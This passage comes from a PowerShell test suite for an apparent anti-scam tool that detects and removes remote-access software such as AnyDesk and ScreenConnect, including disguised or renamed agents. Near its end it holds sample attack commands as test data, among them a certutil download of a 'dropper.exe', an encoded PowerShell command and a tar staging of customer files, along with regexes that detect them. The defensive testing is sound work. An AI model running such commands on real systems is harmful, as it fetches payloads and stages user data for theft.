$splashtopStoreA = [pscustomobject]@{ProductId='splashtop';ProductName='Splashtop Streamer / SOS';Category='remote-support';ArtifactType='AppxPackage';Name='Splashtop.StoreA';Path='C:\Program Files\WindowsApps\Splashtop.StoreA_3.8.400.0_x86';InstallLocation=$null;RegistryPath=$null;PackageFullName='Splashtop.StoreA_3.8.400.0_x86__publisher';DisplayVersion='3.8.400.0';FileVersion=$null}
$splashtopStoreB = [pscustomobject]@{ProductId='splashtop';ProductName='Splashtop Streamer / SOS';Category='remote-support';ArtifactType='AppxPackage';Name='Splashtop.StoreB';Path='C:\Program Files\WindowsApps\Splashtop.StoreB_3.7.600.0_x86';InstallLocation=$null;RegistryPath=$null;PackageFullName='Splashtop.StoreB_3.7.600.0_x86__publisher';DisplayVersion='3.7.600.0';FileVersion=$null}
$managedWithStorePackages = @(New-RemovalCandidates @($syncroService,$syncroLive,$syncroInstall,$splashtopStoreA,$splashtopStoreB) -ManagedIdentityStatus $approvedManagedIdentity)
Assert-True ($managedWithStorePackages.Count -eq 3 -and @($managedWithStorePackages | Where-Object {$_.IsManagedSuite}).Count -eq 1 -and @($managedWithStorePackages | Where-Object {$_.ProductId -eq 'splashtop' -and -not $_.IsManagedSuite}).Count -eq 2) 'Separate Splashtop Store packages are never claimed as CompuTek merely because approved Syncro is installed'
$syncroOnlyManagedCandidate = @($managedWithStorePackages | Where-Object {$_.IsManagedSuite})[0]
Assert-True (@($syncroOnlyManagedCandidate.ProductIds) -notcontains 'splashtop' -and -not (Test-FindingBelongsToCandidate -Finding $splashtopStoreA -Candidate $syncroOnlyManagedCandidate)) 'Verification of managed Syncro does not wait for or remove an unrelated Splashtop Store package'
$protectedSplashtopCandidate = @($managedWithHidden | Where-Object {$_.IsManagedSuite})[0]
$separateSplashtopCandidate = @($managedWithHidden | Where-Object {-not $_.IsManagedSuite})[0]
$protectedStoreDecisions = @{}
$protectedStoreDecisions[$protectedSplashtopCandidate.Id] = 'ProtectedManagedAccess'
$protectedStoreDecisions[$separateSplashtopCandidate.Id] = 'Remove'
Assert-True (Test-CandidateHasKeptProductPeer -Candidate $separateSplashtopCandidate -AllCandidates $managedWithHidden -DecisionById $protectedStoreDecisions) 'Protected managed access blocks product-wide fallback while a separate same-product item is removed'

$anyDeskInstall = [pscustomobject]@{ProductId='anydesk';ProductName='AnyDesk';Category='remote-support';ArtifactType='InstalledProgram';Name='AnyDesk';Path='C:\Program Files (x86)\AnyDesk';InstallLocation='C:\Program Files (x86)\AnyDesk';RegistryPath='HKLM:\Software\Uninstall\AnyDesk';PackageFullName=$null;DisplayVersion='9.7.15';FileVersion=$null;SignatureStatus='Unknown';CompanyName=''}
$anyDeskWindowsHost = [pscustomobject]@{ProductId='anydesk';ProductName='AnyDesk';Category='remote-support';ArtifactType='Process';Name='rundll32.exe';Path=(Join-Path $env:SystemRoot 'SysWOW64\rundll32.exe');InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='10.0.26100.1';SignatureStatus='Valid';CompanyName='Microsoft Corporation';Signer='CN=Microsoft Corporation'}
$anyDeskScopes = @(New-RemovalCandidates @($anyDeskInstall,$anyDeskWindowsHost) -ManagedIdentityStatus $unapprovedManagedIdentity)
Assert-True ($anyDeskScopes.Count -eq 1 -and $anyDeskScopes[0].DetectedVersion -eq '9.7.15' -and $anyDeskWindowsHost.SupportingOnly -and @($anyDeskScopes[0].Locations | Where-Object {$_ -match '(?i)\\windows\\'}).Count -eq 0) 'A Microsoft rundll32 helper is supporting evidence for AnyDesk, not a duplicate agent or removable Windows process'
$anyDeskPrefixedInstall = $anyDeskInstall.PSObject.Copy()
$anyDeskPrefixedInstall.DisplayVersion = 'ad 9.7.15'
$anyDeskService = [pscustomobject]@{ProductId='anydesk';ProductName='AnyDesk';Category='remote-support';ArtifactType='Service';Name='AnyDesk';Path='C:\Program Files (x86)\AnyDesk\AnyDesk.exe';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='9.7.15';SignatureStatus='Valid';CompanyName='AnyDesk Software GmbH'}
$anyDeskTempUninstaller = [pscustomobject]@{ProductId='anydesk';ProductName='AnyDesk';Category='remote-support';ArtifactType='File';Name='AnyDeskUninst1234.exe';Path='C:\Users\Victim\AppData\Local\Temp\AnyDeskUninst1234.exe';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='9.7.15';SignatureStatus='Valid';CompanyName='AnyDesk Software GmbH'}
$anyDeskPrintDriver = [pscustomobject]@{ProductId='anydesk';ProductName='AnyDesk';Category='remote-support';ArtifactType='File';Name='AnyDeskPrintDriverRenderFilter.dll';Path='C:\Users\Victim\AppData\Roaming\AnyDesk\printer_driver\AnyDeskPrintDriverRenderFilter.dll';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='10.0.10011.16384';SignatureStatus='Valid';CompanyName='Windows DDK provider'}
$anyDeskFieldScopes = @(New-RemovalCandidates @($anyDeskPrefixedInstall,$anyDeskService,$anyDeskTempUninstaller,$anyDeskPrintDriver) -ManagedIdentityStatus $unapprovedManagedIdentity)
Assert-True ($anyDeskFieldScopes.Count -eq 1 -and $anyDeskFieldScopes[0].DetectedVersion -eq '9.7.15' -and $anyDeskFieldScopes[0].Findings.Count -eq 3 -and $anyDeskPrintDriver.SupportingOnly) 'One AnyDesk installation is displayed once despite a prefixed uninstall version, temporary uninstaller, and printer-driver build version'
$anyDeskPortable = [pscustomobject]@{ProductId='anydesk';ProductName='AnyDesk';Category='remote-support';ArtifactType='Process';Name='AnyDesk.exe';Path='C:\Users\Victim\Downloads\AnyDesk.exe';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='8.0.0';SignatureStatus='Valid';CompanyName='AnyDesk Software GmbH'}
$anyDeskWithPortableScopes = @(New-RemovalCandidates @($anyDeskPrefixedInstall,$anyDeskService,$anyDeskPrintDriver,$anyDeskPortable) -ManagedIdentityStatus $unapprovedManagedIdentity)
Assert-True ($anyDeskWithPortableScopes.Count -eq 2 -and @($anyDeskWithPortableScopes | Where-Object {$_.DetectedVersion -eq '8.0.0'}).Count -eq 1) 'A separately running AnyDesk portable copy with another version stays independently removable'

$storeTeamPackage = [pscustomobject]@{ProductId='team-remote-desktop';ProductName='Team Remote Desktop (Microsoft Store)';Category='remote-support';ArtifactType='AppxPackage';Name='YellowElephantProductions.TeamRemoteDesktop';Path='C:\Program Files\WindowsApps\YellowElephantProductions.TeamRemoteDesktop_1.2.90.0_x64__publisher';InstallLocation=$null;RegistryPath=$null;PackageFullName='YellowElephantProductions.TeamRemoteDesktop_1.2.90.0_x64__publisher';DisplayVersion='1.2.90.0';FileVersion=$null}
$storeTeamProcess = [pscustomobject]@{ProductId='team-remote-desktop';ProductName='Team Remote Desktop (Microsoft Store)';Category='remote-support';ArtifactType='Process';Name='TeamRemoteDesktop.exe';Path='C:\Program Files\WindowsApps\YellowElephantProductions.TeamRemoteDesktop_1.2.90.0_x64__publisher\TeamRemoteDesktop\TeamRemoteDesktop.exe';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion=$null}
$storeTeamHelper = [pscustomobject]@{ProductId='team-remote-desktop';ProductName='Team Remote Desktop (Microsoft Store)';Category='remote-support';ArtifactType='Process';Name='crashpad_handler.exe';Path='C:\Program Files\WindowsApps\YellowElephantProductions.TeamRemoteDesktop_1.2.90.0_x64__publisher\TeamRemoteDesktop\crashpad_handler.exe';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='0.12.2'}
$storeTeamScopes = @(New-RemovalCandidates @($storeTeamPackage,$storeTeamProcess,$storeTeamHelper) -ManagedIdentityStatus $unapprovedManagedIdentity)
Assert-True ($storeTeamScopes.Count -eq 1 -and $storeTeamScopes[0].DetectedVersion -eq '1.2.90.0' -and $storeTeamScopes[0].Findings.Count -eq 3) 'One Store installation is displayed once even when its helper executable has a different component version'

$teamViewerShortcutA = [pscustomobject]@{ProductId='teamviewer';ProductName='TeamViewer';Category='remote-support';ArtifactType='File';Name='TeamViewer.lnk';Path='C:\ProgramData\Microsoft\Windows\Start Menu\Programs\TeamViewer.lnk';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion=$null}
$teamViewerShortcutB = [pscustomobject]@{ProductId='teamviewer';ProductName='TeamViewer';Category='remote-support';ArtifactType='File';Name='TeamViewer.lnk';Path='C:\Users\Public\Desktop\TeamViewer.lnk';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion=$null}
$teamViewerShortcutScopes = @(New-RemovalCandidates @($teamViewerStartFinding,$teamViewerShortcutA,$teamViewerShortcutB) -ManagedIdentityStatus $unapprovedManagedIdentity)
Assert-True ($teamViewerShortcutScopes.Count -eq 1 -and $teamViewerShortcutScopes[0].Findings.Count -eq 3) 'Start registration and shortcut evidence for the same product are one technician decision'

$keepSelection = @(ConvertTo-CompuTekCandidateSelection -Text 'KEEP 1,3-5' -Maximum 7 -ExpectedAction KEEP)
$removeSelection = @(ConvertTo-CompuTekCandidateSelection -Text 'REMOVE 2,6-7' -Maximum 7 -ExpectedAction REMOVE)
$openSelection = @(ConvertTo-CompuTekCandidateSelection -Text 'OPEN 1,4-5' -Maximum 7 -ExpectedAction OPEN)
Assert-True (($keepSelection -join ',') -eq '1,3,4,5' -and ($removeSelection -join ',') -eq '2,6,7' -and ($openSelection -join ',') -eq '1,4,5') 'Batch decisions and folder opening accept comma-separated numbers and ranges'
$keepNoneSelection = @(ConvertTo-CompuTekCandidateSelection -Text 'KEEP NONE' -Maximum 7 -ExpectedAction KEEP)
$removeAllSelection = @(ConvertTo-CompuTekCandidateSelection -Text 'REMOVE ALL' -Maximum 7 -ExpectedAction REMOVE)
Assert-True ($keepNoneSelection.Count -eq 0 -and ($removeAllSelection -join ',') -eq '1,2,3,4,5,6,7') 'KEEP NONE and REMOVE ALL explicitly classify every finding for removal'
$invalidSelectionRejected = $false
try { ConvertTo-CompuTekCandidateSelection -Text 'REMOVE 8' -Maximum 7 -ExpectedAction REMOVE | Out-Null } catch { $invalidSelectionRejected = $true }
Assert-True $invalidSelectionRejected 'Batch decisions reject unavailable agent numbers'

$installerTestRoot = Join-Path $artifactRoot ('InstallerOpenTest-' + [Guid]::NewGuid().ToString('N'))
try {
    $downloadFolder = New-Item -Path (Join-Path $installerTestRoot 'Downloads') -ItemType Directory -Force
    $downloadedInstaller = Join-Path $downloadFolder.FullName 'RemoteSupportSetup.exe'
    Set-Content -LiteralPath $downloadedInstaller -Value 'test' -Encoding ASCII
    $installerCandidate = [pscustomobject]@{Findings=@(
        [pscustomobject]@{ArtifactType='File';Path=$downloadedInstaller;SourcePath=$null},
        [pscustomobject]@{ArtifactType='InstalledProgram';Path=$downloadFolder.FullName;SourcePath=$null}
    )}
    $installerFiles = @(Get-CandidateInstallerFiles $installerCandidate)
    Assert-True ($installerFiles.Count -eq 1 -and $installerFiles[0] -eq $downloadedInstaller) 'OPEN targets a detected downloaded installer file rather than an installed-program folder'
} finally {
    $resolvedInstallerTestRoot = [IO.Path]::GetFullPath($installerTestRoot)
    if ($resolvedInstallerTestRoot.StartsWith($artifactRoot + [IO.Path]::DirectorySeparatorChar,[StringComparison]::OrdinalIgnoreCase) -and (Test-Path -LiteralPath $resolvedInstallerTestRoot)) {
        Remove-Item -LiteralPath $resolvedInstallerTestRoot -Recurse -Force
    }
}

$hiddenScreenConnect = New-TestEvidence @{
    ArtifactType='Service';Name='ScreenConnect Client 0123456789abcdef';DisplayName='ScreenConnect Client 0123456789abcdef'
    Path='C:\Users\Victim\AppData\Roaming\Adobe\AdobeReader.exe';CommandLine='"C:\Users\Victim\AppData\Roaming\Adobe\AdobeReader.exe" -service'
    OriginalFilename='ScreenConnect.ClientService.exe';FileName='AdobeReader.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $hiddenScreenConnect)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'screenconnect') 'Hidden ScreenConnect service with a variable service name is detected'
Assert-True ($matches[0].Strength -eq 'High') 'Hidden ScreenConnect evidence is high confidence'

$renamedAnyDesk = New-TestEvidence @{
    ArtifactType='Process';Name='support.exe';DisplayName='support.exe';Path='C:\Users\Victim\AppData\Local\Temp\support.exe'
    OriginalFilename='AnyDesk.exe';ProductName='AnyDesk';FileName='support.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $renamedAnyDesk)
Assert-True ($matches.Product.id -contains 'anydesk') 'Renamed AnyDesk executable is detected from original filename/product metadata'

$modernNable = New-TestEvidence @{
    ArtifactType='Service';Name='MSPAgent';DisplayName='MSP Agent';Path='C:\Program Files (x86)\Msp Agent\msp-agent-core.exe'
    ProductName='MSP Agent by N-able';OriginalFilename='msp-agent-core.exe';FileName='msp-agent-core.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $modernNable)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'n-able-rmm') 'The current N-able MSPAgent service and executable are detected as N-central/N-sight RMM'
$legacyNable = New-TestEvidence @{
    ArtifactType='Service';Name='Windows Agent Service';DisplayName='Windows Agent Service';Path='C:\Program Files (x86)\N-able Technologies\Windows Agent\bin\agent.exe';FileName='agent.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $legacyNable)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'n-able-rmm') 'A legacy N-able Windows Agent is detected from its vendor-specific installation path without treating every agent.exe as RMM'
$ninjaRemotePlayer = New-TestEvidence @{
    ArtifactType='File';Name='ncplayer.exe';DisplayName='ncplayer.exe';Path='C:\Users\Victim\AppData\Roaming\NinjaRemote\ncplayer.exe';FileName='ncplayer.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $ninjaRemotePlayer)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'ninjaone') 'Ninja Remote ncplayer in its exact NinjaRemote folder is detected as NinjaOne remote-support software'

$teamViewerStore = New-TestEvidence @{
    ArtifactType='StartApp';Name='TeamViewer Remote';DisplayName='TeamViewer Remote';PackageName='TeamViewer.Remote'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $teamViewerStore)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'teamviewer' -and @($matches[0].Product.storeProductIds) -contains 'XPDM17HK323C4X') 'TeamViewer Remote is detected through its Start registration and retains its exact Store product ID'
$teamRemoteDesktopStore = New-TestEvidence @{
    ArtifactType='StartApp';Name='Team Remote Desktop';DisplayName='Team Remote Desktop'
    PackageName='YellowElephantProductions.TeamRemoteDesktop_p3e1zgp7z7szg!App'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $teamRemoteDesktopStore)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'team-remote-desktop' -and @($matches[0].Product.storeProductIds) -contains '9P90CMJ610D0') 'The exact Team Remote Desktop Start registration and Store product ID are detected'

$goToAssistService = New-TestEvidence @{
    ArtifactType='Service';Name='GoToAssist Remote Support Customer';DisplayName='GoToAssist Remote Support Customer'
    Path='C:\Program Files (x86)\LogMeInInc\GoToAssist Remote Support Customer\g2ax_service.exe';FileName='g2ax_service.exe';OriginalFilename='g2ax_service.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $goToAssistService)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'gotoassist') 'GoToAssist Remote Support and its g2ax service are detected'
$goToOpener = New-TestEvidence @{
    ArtifactType='InstalledProgram';Name='GoTo Opener';DisplayName='GoTo Opener';Path='C:\Users\Victim\AppData\Local\GoToOpener\GoToOpener.exe'
    ProductName='GoTo Opener';Publisher='GoTo Technologies USA, LLC';FileName='GoToOpener.exe';OriginalFilename='GoToOpener.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $goToOpener)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'goto-opener') 'GoTo Opener is detected separately from the GoToAssist agent'
$ordinaryGoToApp = New-TestEvidence @{
    ArtifactType='InstalledProgram';Name='GoTo';DisplayName='GoTo';Path='C:\Users\Victim\AppData\Local\Programs\GoTo\GoTo.exe'
    ProductName='GoTo';Publisher='GoTo Technologies USA, LLC';FileName='GoTo.exe';OriginalFilename='GoTo.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $ordinaryGoToApp)
Assert-True ($matches.Product.id -notcontains 'gotoassist' -and $matches.Product.id -notcontains 'goto-opener') 'The ordinary GoTo meeting/communications app is not mislabeled as GoToAssist or GoTo Opener'

$genericVncViewer = New-TestEvidence @{
    ArtifactType='File';Name='vncviewer.exe';DisplayName='vncviewer.exe';Path='C:\Temp\vncviewer.exe';FileName='vncviewer.exe';OriginalFilename='vncviewer.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $genericVncViewer)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'vnc-viewer-generic') 'An otherwise unidentified VNC Viewer is shown once instead of as three vendors'
$realVncViewer = New-TestEvidence @{
    ArtifactType='File';Name='vncviewer.exe';DisplayName='VNC Viewer';Path='C:\Program Files\RealVNC\VNC Viewer\vncviewer.exe';FileName='vncviewer.exe';OriginalFilename='vncviewer.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $realVncViewer)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'realvnc') 'A vendor-specific VNC path suppresses the generic fallback finding'

$desktopNow = New-TestEvidence @{
    ArtifactType='File';Name='desktopnow.exe';DisplayName='desktopnow.exe';Path='C:\Program Files (x86)\NCH Software\DesktopNow\desktopnow.exe'
    FileName='desktopnow.exe';OriginalFilename='desktopnow.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $desktopNow)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'desktopnow') 'DesktopNow is detected by its vendor-specific executable and installation path'

$heartbeatInstaller = New-TestEvidence @{
    ArtifactType='File';Name='hbrm-installer.exe';DisplayName='hbrm-installer.exe';Path='C:\Users\Technician\Downloads\hbrm-installer.exe'
    FileName='hbrm-installer.exe';OriginalFilename='hbrm-installer.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $heartbeatInstaller)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'heartbeat-rm') 'HeartbeatRM installer artifacts are detected before an agent is installed'

$miradoreClient = New-TestEvidence @{
    ArtifactType='Process';Name='MiradoreClient.exe';DisplayName='MiradoreClient.exe';Path='C:\Program Files\Miradore\OnlineClient\bin\MiradoreClient.exe'
    FileName='MiradoreClient.exe';OriginalFilename='MiradoreClient.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $miradoreClient)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'miradore') 'Miradore is detected through its documented client process and agent path'

$remoteCall = New-TestEvidence @{
    ArtifactType='File';Name='rxstartsupport.exe';DisplayName='rxstartsupport.exe';Path='C:\Users\Victim\Downloads\rxstartsupport.exe'
    FileName='rxstartsupport.exe';OriginalFilename='rxstartsupport.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $remoteCall)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'remotecall') 'RSUPPORT RemoteCall is detected from its vendor-specific support executable'

$genericAgent = New-TestEvidence @{
    ArtifactType='File';Name='agentu.exe';DisplayName='agentu.exe';Path='C:\Program Files\Unrelated Vendor\agentu.exe'
    FileName='agentu.exe';OriginalFilename='agentu.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $genericAgent)
Assert-True ($matches.Product.id -notcontains 'remotecall') 'The generic agentu.exe name does not identify unrelated software as RemoteCall'

$genericPcStarter = New-TestEvidence @{
    ArtifactType='File';Name='pcstarter.exe';DisplayName='pcstarter.exe';Path='C:\Program Files\Unrelated Vendor\pcstarter.exe'
    FileName='pcstarter.exe';OriginalFilename='pcstarter.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $genericPcStarter)
Assert-True ($matches.Product.id -notcontains 'turbomeeting') 'The generic pcstarter.exe name does not identify unrelated software as TurboMeeting'

$simpleHelpJWrapper = New-TestEvidence @{
    ArtifactType='File';Name='windowslauncher.exe';DisplayName='windowslauncher.exe';Path='C:\ProgramData\JWrapper-Remote Access\windowslauncher.exe'
    FileName='windowslauncher.exe';OriginalFilename='windowslauncher.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $simpleHelpJWrapper)
Assert-True ($matches.Count -eq 1 -and $matches[0].Product.id -eq 'simplehelp') 'A generic SimpleHelp launcher is detected only when its vendor-specific JWrapper path confirms it'

$zohoBooks = New-TestEvidence @{
    ArtifactType='InstalledProgram';Name='Zoho Books';DisplayName='Zoho Books';Path='C:\Program Files\Zoho\Books\books.exe'
    Publisher='Zoho Corporation';ProductName='Zoho Books';FileName='books.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $zohoBooks)
Assert-True ($matches.Product.id -notcontains 'zoho-assist') 'Broad Zoho publisher does not misidentify another Zoho product as Zoho Assist'

$autodeskInstaller = New-TestEvidence @{
    ArtifactType='File';Name='Autodesk_DWG_TrueView_setup.exe';DisplayName='Autodesk DWG TrueView';
    Path='C:\Users\Technician\Downloads\Autodesk_DWG_TrueView_setup.exe';ProductName='Autodesk Installer';FileName='Autodesk_DWG_TrueView_setup.exe'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $autodeskInstaller)
Assert-True ($matches.Product.id -notcontains 'todesk') 'Token-boundary matching does not misidentify Autodesk as ToDesk'

$quickAssist = New-TestEvidence @{
    ArtifactType='AppxPackage';Name='MicrosoftCorporationII.QuickAssist';DisplayName='MicrosoftCorporationII.QuickAssist'
    PackageName='MicrosoftCorporationII.QuickAssist_2026.1.0.0_x64';Path='C:\Program Files\WindowsApps\MicrosoftCorporationII.QuickAssist_2026.1.0.0_x64'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $quickAssist)
Assert-True ($matches.Product.id -contains 'quick-assist') 'Microsoft Quick Assist AppX package is detected'

$rdp = New-TestEvidence @{
    ArtifactType='NativeFeature';Name='Windows Remote Desktop';DisplayName='Windows Remote Desktop is enabled'
    ProductName='Windows Remote Desktop (RDP)'
}
$matches = @(Find-CompuTekProductMatch -Catalog $catalog -Evidence $rdp)
Assert-True ($matches.Product.id -contains 'windows-rdp') 'Enabled Windows Remote Desktop configuration is detected'

Assert-True (Test-CompuTekUserWritablePath 'C:\Users\Victim\AppData\Roaming\Adobe\AdobeReader.exe') 'AppData service path is treated as user-writable and suspicious'
Assert-True (-not (Test-CompuTekUserWritablePath 'C:\Windows\System32\svchost.exe')) 'System32 is not treated as a user-writable path'

$path = Get-CompuTekExecutablePath '"C:\Users\Victim\AppData\Roaming\Tool\agent.exe" --service'
Assert-True ($path -eq 'C:\Users\Victim\AppData\Roaming\Tool\agent.exe') 'Quoted service executable path is parsed correctly'

$unquoted = Split-CompuTekUninstallCommand 'C:\Program Files\Vendor\uninstall.exe /quiet'
Assert-True ($unquoted.FilePath -eq 'C:\Program Files\Vendor\uninstall.exe') 'Unquoted uninstall path containing spaces is parsed through .exe'
Assert-True (@($unquoted.Arguments) -contains '/quiet') 'Uninstall arguments are preserved'

$msi = Split-CompuTekUninstallCommand 'MsiExec.exe /I{12345678-1234-1234-1234-1234567890AB}'
Assert-True ($msi.FilePath -eq 'msiexec.exe' -and @($msi.Arguments) -contains '/x') 'MSI maintenance command is converted to an uninstall command'

$noArgumentUninstall = & $scannerModule {
    param($executablePath)
    $script:ArgumentListWasPassed = $true
    function Start-Process {
        param($FilePath,$ArgumentList,$PassThru,$ErrorAction)
        $script:ArgumentListWasPassed = $PSBoundParameters.ContainsKey('ArgumentList')
        $fake = [pscustomobject]@{ExitCode=0}
        $fake | Add-Member -MemberType ScriptMethod -Name WaitForExit -Value { param($milliseconds) return $true }
        return $fake
    }
    try {
        $result = Invoke-CompuTekUninstallCommand -Command ('"{0}"' -f $executablePath) -TimeoutSeconds 10
        return [pscustomobject]@{Result=$result;ArgumentListWasPassed=$script:ArgumentListWasPassed}
    } finally {
        Remove-Item Function:\Start-Process -Force -ErrorAction SilentlyContinue
    }
} (Join-Path $env:SystemRoot 'System32\where.exe')
Assert-True ($noArgumentUninstall.Result.Success -and -not $noArgumentUninstall.ArgumentListWasPassed) 'An argument-free registered uninstaller starts without an invalid empty ArgumentList'

$timedOutUninstall = & $scannerModule {
    param($executablePath)
    function Start-Process {
        param($FilePath,$ArgumentList,$PassThru,$ErrorAction)
        $fake = [pscustomobject]@{ExitCode=$null;Killed=$false}
        $fake | Add-Member -MemberType ScriptMethod -Name WaitForExit -Value { param($milliseconds) return $false }
        $fake | Add-Member -MemberType ScriptMethod -Name Kill -Value { $this.Killed = $true }
        return $fake
    }
    try {
        return Invoke-CompuTekUninstallCommand -Command ('"{0}" /quiet' -f $executablePath) -TimeoutSeconds 10
    } finally {
        Remove-Item Function:\Start-Process -Force -ErrorAction SilentlyContinue
    }
} (Join-Path $env:SystemRoot 'System32\where.exe')
Assert-True ($timedOutUninstall.TimedOut -and -not $timedOutUninstall.Success -and $null -eq $timedOutUninstall.ExitCode) 'A stuck offline uninstaller returns a timeout result instead of blocking indefinitely'

$postScamTokens = $null
$postScamErrors = $null
$postScamPath = Join-Path $repoRoot 'scripts\PostScam_SystemIntegrityScanner.ps1'
$postScamSource = Get-Content -LiteralPath $postScamPath -Raw
$postScamAst = [System.Management.Automation.Language.Parser]::ParseFile($postScamPath,[ref]$postScamTokens,[ref]$postScamErrors)
foreach ($functionName in @('Test-CompuTekPostScamUserWritableRisk','Test-CompuTekPostScamPersistenceText','Get-CompuTekDefenderFindingName','Test-CompuTekDefenderConfigurationNoOp','Test-CompuTekKnownGenDigitalHostsEntry','Test-CompuTekTrustedScannerScriptPath','Get-CompuTekPostScamDataValue','Get-CompuTekPostScamFirstDataValue','Get-CompuTekPostScamDisplayResource','Get-CompuTekPostScamReason','Get-CompuTekPostScamReviewStep','ConvertTo-CompuTekHtmlText','Get-CompuTekPostScamCategoryLabel','New-CompuTekPostScamHtmlReport','Add-Gap','Get-RecentEvents')) {
    $postScamFunction = @($postScamAst.FindAll({param($node) $node -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $node.Name -eq $functionName},$true))[0]
    Invoke-Expression $postScamFunction.Extent.Text
}
$remoteRegex = '(?i)(screenconnect|anydesk)'
$suspiciousCommandRegex = '(?i)(encodedcommand|invoke-webrequest|\bcertutil(?:\.exe)?\b[^\r\n]*(?:-urlcache|-decode)|\btar(?:\.exe)?\b)'
$script:PostScamUserWritableTextRegex = '(?i)\\users\\[^\\]+\\(?:appdata|downloads|desktop)\\|\\windows\\temp\\'
$script:PostScamTrustedApplicationPathRegex = '(?i)[a-z]:\\users\\[^\\\r\n"]+\\appdata\\local\\microsoft\\(?:(?:teams\\(?:current\\teams|update))|(?:onedrive\\(?:(?:\d+(?:\.\d+)+\\)?(?:onedrive|onedrivelauncher|onedrivestandaloneupdater|filecoauth)))|(?:windowsapps\\ms-teams))\.exe'
Assert-True (-not (Test-CompuTekPostScamPersistenceText 'Service FileSyncHelper installed under C:\Program Files\Vendor')) 'An ordinary recent service installation is supplemental evidence, not an actionable scam backdoor'
Assert-True (-not (Test-CompuTekPostScamPersistenceText 'ScreenConnect Client service installed under C:\Program Files\ScreenConnect')) 'A named remote-support service in Program Files is handled by the remote scanner instead of being called a post-scam backdoor'
Assert-True (Test-CompuTekPostScamPersistenceText 'powershell.exe -EncodedCommand AAAA') 'A suspicious persistence command remains actionable'
Assert-True (Test-CompuTekPostScamPersistenceText 'C:\Users\Victim\AppData\Roaming\helper.exe') 'Persistence from a user-writable profile path remains actionable'
Assert-True (-not (Test-CompuTekPostScamPersistenceText 'PowerShell provider started and Firefox was -os-restarted')) 'The word fragment tar inside started or restarted is not mistaken for the tar archive tool'
Assert-True (-not (Test-CompuTekPostScamPersistenceText 'rundll32.exe shell32.dll,Control_RunDLL')) 'An ordinary Windows rundll32 command is not suspicious by name alone'
Assert-True (Test-CompuTekPostScamPersistenceText 'certutil.exe -urlcache -f https://example.invalid/dropper.exe') 'A certutil download command remains actionable'
Assert-True (Test-CompuTekPostScamPersistenceText 'tar.exe -cf customer-files.tar Documents') 'An actual tar staging command remains actionable'
Assert-True ($postScamSource -match "'Windows PowerShell' -Ids @\(800\)" -and $postScamSource -notmatch "'Windows PowerShell' -Ids @\(400,403,600,800\)") 'Classic PowerShell engine startup and shutdown events are not classified as suspicious commands'
Assert-True ($postScamSource -match 'hehggadaopoacecdllhhajmbjkdcmajg' -and $postScamSource -match '\$isTrustedExtension') 'The exact official ChatGPT extension ID is retained as supplemental inventory instead of a warning'
$defenderMessage = "Microsoft Defender found malware.`r`nName: Trojan:Win32/TestThreat`r`nPath: file:_C:\Temp\bad.exe"
Assert-True ((Get-CompuTekDefenderFindingName -EventId 1116 -Message $defenderMessage) -eq (Get-CompuTekDefenderFindingName -EventId 1117 -Message $defenderMessage)) 'Defender detection and remediation events for the same threat consolidate into one warning group'
$defenderNoOpMessage = "Microsoft Defender Antivirus Configuration has changed.`r`nOld value: Default\Real-Time Protection\DpaDisabled = 0x0`r`nNew value: HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection\DpaDisabled = 0x0"
